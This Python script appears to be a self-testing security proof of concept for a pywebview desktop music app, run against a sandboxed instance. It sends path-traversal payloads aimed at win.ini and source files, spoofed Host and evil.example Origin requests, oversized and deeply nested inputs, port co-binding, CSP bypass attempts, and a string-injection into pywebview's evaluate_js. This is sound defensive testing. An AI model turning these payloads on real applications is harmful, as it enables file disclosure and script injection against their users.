"""Security PoC against a REAL running Atlas Music window (pywebview + WebView2), fake backend service.

Run from repo root:
    .venv/Scripts/python.exe security/poc/poc_live_app.py

* Uses ATLASMUSIC_DATA_DIR=<temp> and ATLASMUSIC_FAKE_SERVICE=1: never touches the user's settings,
  never controls the real media player, never contacts lrclib.net.
* Wraps webview.start() to inject a probe function, then runs the normal app.main.main().
* Probes (a) pywebview's local HTTP server from a SEPARATE process (bind address, Host header, path
  traversal, /js_api/<uid> with the correct and wrong uid, port co-binding), (b) in-page behaviour as a
  post-XSS attacker would see it (CSP, pywebview internals, flood), then closes the window.
Results: printed and written to security/poc/poc_live_app.out.json
"""
from __future__ import annotations

import json
import os
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
PY = sys.executable
OUT = Path(__file__).with_name('poc_live_app.out.json')

os.environ['ATLASMUSIC_DATA_DIR'] = tempfile.mkdtemp(prefix='atlasmusic-secpoc-')
os.environ['ATLASMUSIC_FAKE_SERVICE'] = '1'
os.environ.pop('ATLASMUSIC_SELFTEST', None)
os.environ.pop('ATLASMUSIC_DEBUG', None)

import webview  # noqa: E402
import app.main as appmain  # noqa: E402

results: dict = {'data_dir': os.environ['ATLASMUSIC_DATA_DIR'], 'pid': os.getpid()}
APP = {}

_orig_init = appmain.App.__init__


def _init(self, *a, **k):
    _orig_init(self, *a, **k)
    APP['app'] = self


appmain.App.__init__ = _init


def log(k, v):
    results[k] = v
    print(f'[poc] {k}: {json.dumps(v, default=str)[:400]}', flush=True)


def wait(pred, timeout):
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        try:
            if pred():
                return True
        except Exception:
            pass
        time.sleep(0.05)
    return False


def js(win, script):
    return win.evaluate_js(script)


def js_async(win, expr, timeout=5.0):
    """Run an async JS expression (string) whose result is stored to window.__R."""
    js(win, 'window.__R=undefined;(async()=>{try{window.__R=JSON.stringify(await (' + expr + '))}'
            'catch(e){window.__R=JSON.stringify({thrown:String(e)})}})();1')
    wait(lambda: js(win, 'window.__R') is not None, timeout)
    raw = js(win, 'window.__R')
    try:
        return json.loads(raw) if raw else None
    except Exception:
        return raw


EXTERNAL_PROBE = r'''
import json, socket, sys, time
host, port, uid = sys.argv[1], int(sys.argv[2]), sys.argv[3]
def raw(req: bytes, timeout=5):
    s = socket.create_connection(('127.0.0.1', port), timeout=timeout)
    s.sendall(req)
    data = b''
    try:
        while True:
            c = s.recv(65536)
            if not c: break
            data += c
    except socket.timeout:
        pass
    s.close()
    head, _, body = data.partition(b'\r\n\r\n')
    status = head.split(b'\r\n', 1)[0].decode('latin-1')
    hdrs = {l.split(b':',1)[0].decode().lower(): l.split(b':',1)[1].strip().decode('latin-1') for l in head.split(b'\r\n')[1:] if b':' in l}
    return status, hdrs, body
def get(path, host_hdr='127.0.0.1:%d' % port):
    st, h, b = raw(('GET %s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n' % (path, host_hdr)).encode('latin-1'))
    return {'status': st, 'len': len(b), 'head': b[:60].decode('utf-8', 'replace')}
def post(path, body: bytes, ctype='text/plain', origin='https://evil.example'):
    st, h, b = raw(('POST %s HTTP/1.1\r\nHost: 127.0.0.1:%d\r\nOrigin: %s\r\nContent-Type: %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n' % (path, port, origin, ctype, len(body))).encode() + body)
    return {'status': st, 'acao': h.get('access-control-allow-origin'), 'body': b[:200].decode('utf-8','replace')}
out = {}
out['index'] = get('/index.html')
out['root'] = get('/')
out['host_spoof_rebinding'] = get('/index.html', 'attacker.example:%d' % port)
trav = ['/../app/main.py', '/..%2fapp%2fmain.py', '/%2e%2e/app/main.py', '/..%5capp%5cmain.py', '/..\\app\\main.py',
        '/%2e%2e%5c%2e%2e%5cWindows%5cwin.ini', '/C:/Windows/win.ini', '/C:%5cWindows%5cwin.ini', '//?/C:/Windows/win.ini',
        '/%5c%5c?%5cC:%5cWindows%5cwin.ini', '/index.html::$DATA', '/index.html.', '/INDEX.HTML', '/../contracts/PROTOCOL.md',
        '/..%c0%afapp/main.py', '/....//app/main.py', '/core/../../app/main.py', '/js_api/' + uid]
out['traversal'] = {p: get(p) for p in trav}
cmd = json.dumps({'protocol':'1.0','type':'command','name':'window.minimize','request_id':'x','payload':{}})
body = json.dumps({'uid': 'master', 'function': 'send_command', 'params': [cmd], 'id': '1'}).encode()
out['js_api_correct_uid'] = post('/js_api/' + uid, body)
out['js_api_correct_uid_window_uid_guess'] = post('/js_api/' + uid, json.dumps({'uid': uid, 'function': 'send_command', 'params': [cmd]}).encode())
out['js_api_wrong_uid'] = post('/js_api/00000000-0000-1000-8000-000000000000', body)
out['js_api_non_json'] = post('/js_api/' + uid, b'{not json')
out['js_api_5mb'] = post('/js_api/' + uid, b'{"uid":"' + b'a' * 5_000_000 + b'"}')
out['options_preflight'] = raw(('OPTIONS /js_api/%s HTTP/1.1\r\nHost: 127.0.0.1:%d\r\nOrigin: https://evil.example\r\nAccess-Control-Request-Method: POST\r\nConnection: close\r\n\r\n' % (uid, port)).encode())[0]
# co-binding the same port from another process (same user)
cb = {}
for opt in ('none', 'SO_REUSEADDR'):
    s = socket.socket()
    if opt == 'SO_REUSEADDR':
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.bind(('127.0.0.1', port)); s.listen(5); cb[opt] = 'BOUND'
        s.settimeout(0.5)
        hits = 0
        for i in range(10):
            try:
                c = socket.create_connection(('127.0.0.1', port), timeout=1)
                try:
                    a, _ = s.accept(); hits += 1; a.close()
                except socket.timeout:
                    pass
                c.close()
            except OSError:
                pass
        cb[opt] += ' (attacker accepted %d/10 connections)' % hits
    except OSError as e:
        cb[opt] = 'bind failed: %s' % e
    finally:
        s.close()
out['cobind'] = cb
print(json.dumps(out))
'''


def probe():
    try:
        _probe()
    except Exception as e:
        log('probe_crashed', f'{type(e).__name__}: {e}')
    finally:
        OUT.write_text(json.dumps(results, indent=2, default=str), encoding='utf-8')
        try:
            webview.windows[0].destroy()
        except Exception:
            pass


def _probe():
    if not wait(lambda: APP.get('app') and APP['app'].hub.ready, 30):
        log('ready', False)
        return
    app = APP['app']
    win = webview.windows[0]
    srv = webview.http.global_server
    import uuid as _uuid
    u = _uuid.UUID(srv.uid)
    log('server', {'address': srv.address, 'port': srv.port, 'root_path': srv.root_path, 'uid': srv.uid,
                   'uid_version': u.version, 'uid_node_is_mac': hex(u.node), 'uid_clock_seq_bits': 14,
                   'uid_time_utc': time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime((u.time - 0x01b21dd213814000) / 1e7)),
                   'js_callback_registered': list(srv.js_callback.keys())})
    log('page_origin', js(win, 'location.origin'))
    log('pywebview_keys', js(win, 'JSON.stringify(Object.keys(window.pywebview))'))
    log('pywebview_api_keys', js(win, 'JSON.stringify(Object.keys(window.pywebview.api))'))

    # ---- bind address (netstat for our pid)
    ns = subprocess.run(['netstat', '-ano', '-p', 'TCP'], capture_output=True, text=True).stdout
    mine = [l.split() for l in ns.splitlines() if l.strip().endswith(str(os.getpid())) and 'LISTENING' in l]
    log('listening_sockets_of_app_pid', [' '.join(x) for x in mine])

    # ---- external process probes
    p = subprocess.run([PY, '-I', '-c', EXTERNAL_PROBE, '127.0.0.1', str(srv.port), srv.uid],
                       capture_output=True, text=True, timeout=120)
    try:
        ext = json.loads(p.stdout.strip().splitlines()[-1])
    except Exception:
        ext = {'stdout': p.stdout[-2000:], 'stderr': p.stderr[-2000:]}
    log('external_process', ext)
    log('minimized_after_js_api_post', bool(__import__('app.winutil', fromlist=['x']).user32.IsIconic(app.wctrl.hwnd)))

    # ---- CSP (code that runs later, in page context, outside the evaluate_js call stack)
    js(win, "window.__V=[];document.addEventListener('securitypolicyviolation',e=>window.__V.push(e.violatedDirective+' '+(e.blockedURI||'')));1")
    js(win, "(function(){var s=document.createElement('script');s.textContent='window.__inline=1';document.body.appendChild(s);"
            "document.body.insertAdjacentHTML('beforeend','<img id=__x src=x onerror=\"window.__onerr=1\">');"
            "setTimeout('window.__strtimeout=1',0);"
            "setTimeout(function(){try{eval('window.__eval=1')}catch(e){window.__evalerr=String(e)}"
            "try{new Function('window.__fn=1')()}catch(e){window.__fnerr=String(e)}},0);"
            "fetch('http://127.0.0.2:9/x').then(()=>{window.__fetch='sent'},e=>{window.__fetch=String(e)});"
            "var i=document.createElement('iframe');i.src='http://127.0.0.2:9/';document.body.appendChild(i);})();1")
    time.sleep(1.5)
    log('csp', js(win, "JSON.stringify({inline:window.__inline||null,onerror:window.__onerr||null,"
                      "string_timeout:window.__strtimeout||null,eval:window.__eval||window.__evalerr||null,"
                      "new_function:window.__fn||window.__fnerr||null,fetch:window.__fetch||null,violations:window.__V})"))

    # ---- pywebview internals reachable from page JS (post-XSS amplification)
    rect0 = __import__('app.winutil', fromlist=['x']).window_rect(app.wctrl.hwnd)
    js(win, "window.pywebview._jsApiCallback('pywebviewMoveWindow',[5,5],'m');1")
    time.sleep(0.5)
    rect1 = __import__('app.winutil', fromlist=['x']).window_rect(app.wctrl.hwnd)
    log('pywebviewMoveWindow_from_page', {'before': rect0, 'after': rect1})

    def raw_call(name, params, vid='v1'):
        return js_async(win, "new Promise(r=>{var n=%s;window.pywebview._returnValuesCallbacks[n]=window.pywebview._returnValuesCallbacks[n]||{};"
                             "window.pywebview._returnValuesCallbacks[n][%s]=function(o){r(o)};"
                             "window.pywebview._jsApiCallback(n,%s,%s);setTimeout(()=>r('no reply'),3000)})"
                        % (json.dumps(name), json.dumps(vid), json.dumps(params), json.dumps(vid)))

    for name in ['__class__', '__class__.__base__.__subclasses__', '__class__.__class__.__call__',
                 '__init_subclass__', '__getattribute__']:
        res = raw_call(name, ['__class__'] if name == '__getattribute__' else [])
        if isinstance(res, dict) and res.get('isError'):
            err = json.loads(res['value'])
            res = {'isError': True, 'name': err.get('name'), 'message': err.get('message')[:120],
                   'stack_leaks_paths': ('site-packages' in err.get('stack', '') or 'Python' in err.get('stack', '')),
                   'stack_head': err.get('stack', '')[-300:]}
        log(f'dunder_walk_from_None:{name}', res)
    res = raw_call('send_command', {'a': 1})
    log('send_command_with_dict_params', res)
    # value_id goes unescaped into pywebview's own f-string evaluate_js (util.py js_bridge_call)
    js(win, "window.__pwn=0;window.pywebview._returnValuesCallbacks['send_command']=window.pywebview._returnValuesCallbacks['send_command']||{};"
            "window.pywebview._jsApiCallback('send_command',['{}'],'x\"]=0;window.__pwn=1;//');1")
    time.sleep(1.0)
    log('value_id_injection_into_pywebview_fstring_evaluate_js', js(win, 'window.__pwn'))

    # ---- flood: 2000 concurrent commands from page JS
    import threading as _t
    th0 = _t.active_count()
    peak = [th0]
    stop = [False]

    def sampler():
        while not stop[0]:
            peak[0] = max(peak[0], _t.active_count())
            time.sleep(0.005)
    st = _t.Thread(target=sampler, daemon=True)
    st.start()
    t0 = time.monotonic()
    r = js_async(win, "Promise.all(Array.from({length:2000},(_, i)=>window.pywebview.api.send_command(JSON.stringify("
                      "{protocol:'1.0',type:'command',name:'settings.update',request_id:'f'+i,payload:{key:'offset_ms',value:(i%40)*10}}))))"
                      ".then(a=>a.filter(x=>JSON.parse(x).payload.ok).length)", timeout=120)
    dt = time.monotonic() - t0
    stop[0] = True
    log('flood_2000_settings_update', {'ok_count': r, 'seconds': round(dt, 2), 'python_threads_before': th0,
                                       'python_threads_peak': peak[0]})
    big = js_async(win, "window.pywebview.api.send_command('['.repeat(60000)+']'.repeat(60000)).then(x=>JSON.parse(x).payload)")
    log('bridge_120KB_nested_json', big)
    deep = js_async(win, "window.pywebview.api.send_command(JSON.stringify({protocol:'1.0',type:'command',name:'app.get_state',"
                         "request_id:'d',payload:JSON.parse('['.repeat(30000)+']'.repeat(30000))})).then(x=>JSON.parse(x).payload)")
    log('bridge_60KB_nested_payload', deep)

    # ---- navigation lock spot-check (selftest covers more)
    js(win, "location.href='ms-settings:privacy';1")
    js(win, "window.open('http://127.0.0.2:9/','_blank');1")
    time.sleep(1.0)
    log('nav_lock', {'origin_after': js(win, 'location.origin'), 'blocked': app.wctrl.blocked_navigations[-5:]})
    log('log_file_tail', Path(app.paths.log_file).read_text(encoding='utf-8', errors='replace')[-1500:]
        if Path(app.paths.log_file).exists() else None)


_orig_start = webview.start


def _start(func=None, args=None, **kw):
    return _orig_start(func=probe, args=(), **kw)


webview.start = _start

if __name__ == '__main__':
    rc = appmain.main()
    print('[poc] app exit code', rc, flush=True)
    OUT.write_text(json.dumps(results, indent=2, default=str), encoding='utf-8')
